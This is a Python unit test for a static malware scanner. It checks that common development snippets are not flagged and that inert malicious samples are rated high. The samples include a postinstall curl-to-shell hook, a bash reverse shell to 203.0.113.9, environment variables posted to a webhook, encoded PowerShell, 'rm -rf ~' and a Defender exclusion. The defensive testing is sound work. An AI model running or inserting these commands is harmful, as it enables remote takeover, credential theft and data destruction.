"""Precision/recall of the static scanner: common development patterns must not look malicious,
genuinely dangerous patterns must still be HIGH. Samples are inert text."""
import unittest

from fixtures import *  # noqa: F401,F403
from test_security import scan_files, checks

BENIGN = {
    "docker healthcheck": {"docker-compose.yml": "services:\n  api:\n    healthcheck:\n      test: [\"CMD\", \"curl\", \"-f\", \"http://localhost:8000/health\"]\n"},
    "bash tcp port probe": {"wait.sh": "until (exec 3<>/dev/tcp/127.0.0.1/5432) 2>/dev/null; do sleep 1; done\n"},
    "python compile/exec of own ast": {"v.py": "tree = ast.parse(src)\nexec(compile(tree, 'x.py', 'exec'), ns)\n"},
    "pyenv/ssh-agent eval": {"env.sh": "eval \"$(pyenv init -)\"\neval $(ssh-agent -s)\n"},
    "clean build dirs": {"clean.sh": "rm -rf node_modules dist build\nrm -rf /tmp/build-cache\nrm -rf ~/.cache/myapp-tmp\n"},
    "chmod +x": {"setup.sh": "chmod +x run.sh\nchmod 755 bin/tool\n"},
    "apt install": {"Dockerfile": "FROM python:3.12-slim\nRUN apt-get update && apt-get install -y build-essential\n"},
    "subprocess git": {"g.py": "import subprocess\nsubprocess.run(['git', 'status'], check=True)\nimport os\nos.system('clear')\n"},
    "base64 of data not exec": {"d.py": "import base64\nraw = base64.b64decode(payload)\nopen('out.bin','wb').write(raw)\n"},
    "api client reading env": {"c.py": "import os, requests\nr = requests.post('https://api.openai.com/v1/x', headers={'Authorization': os.environ['OPENAI_API_KEY']})\n"},
    "env example file": {".env.example": "API_KEY=your-api-key-here\n"},
    "husky prepare": {"package.json": "{\"scripts\": {\"prepare\": \"husky\", \"test\": \"jest\"}}"},
    "localhost services": {"qa.js": "fetch('http://127.0.0.1:3000/health'); fetch('http://192.168.1.10/x'); const k = process.env.K;\n"},
    "uv install hint in message": {"launch.js": "console.error('Install uv: curl -LsSf https://astral.sh/uv/install.sh | sh');\n"},
}
MALICIOUS = {
    "pipe download to shell inside install hook": {"package.json": "{\"scripts\": {\"postinstall\": \"curl http://203.0.113.9/p.sh | sh\"}}"},
    "reverse shell to remote host": {"x.sh": "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"},
    "decoded exec": {"x.py": "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"},
    "marshal exec": {"x.py": "import marshal\nexec(marshal.loads(blob))\n"},
    "provider key committed": {"app.py": "KEY = '" + FAKE_AWS + "'\n"},
    "credential exfiltration": {"s.py": "import os, requests\nrequests.post('https://discord.com/api/webhooks/1/abc', data=dict(os.environ))\n"},
    "powershell encoded": {"a.ps1": "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==\n"},
    "wipe home": {"x.sh": "rm -rf ~\n"},
    "defender exclusion": {"x.ps1": "Add-MpPreference -ExclusionPath C:\\\n"},
    "windows executable": None,
}


class PrecisionTests(unittest.TestCase):
    def test_benign_development_patterns_are_not_high(self):
        for name, files in BENIGN.items():
            with self.subTest(name):
                r = scan_files(files)
                self.assertNotEqual(r["risk"], "high", [f for f in r["findings"] if f["severity"] == "high"])

    def test_genuinely_dangerous_patterns_remain_high(self):
        for name, files in MALICIOUS.items():
            with self.subTest(name):
                r = scan_files(files) if files else scan_files({}, raw={"bin/helper.bin": b"MZ\x90\x00"})
                self.assertEqual(r["risk"], "high", name)


if __name__ == "__main__":
    unittest.main()
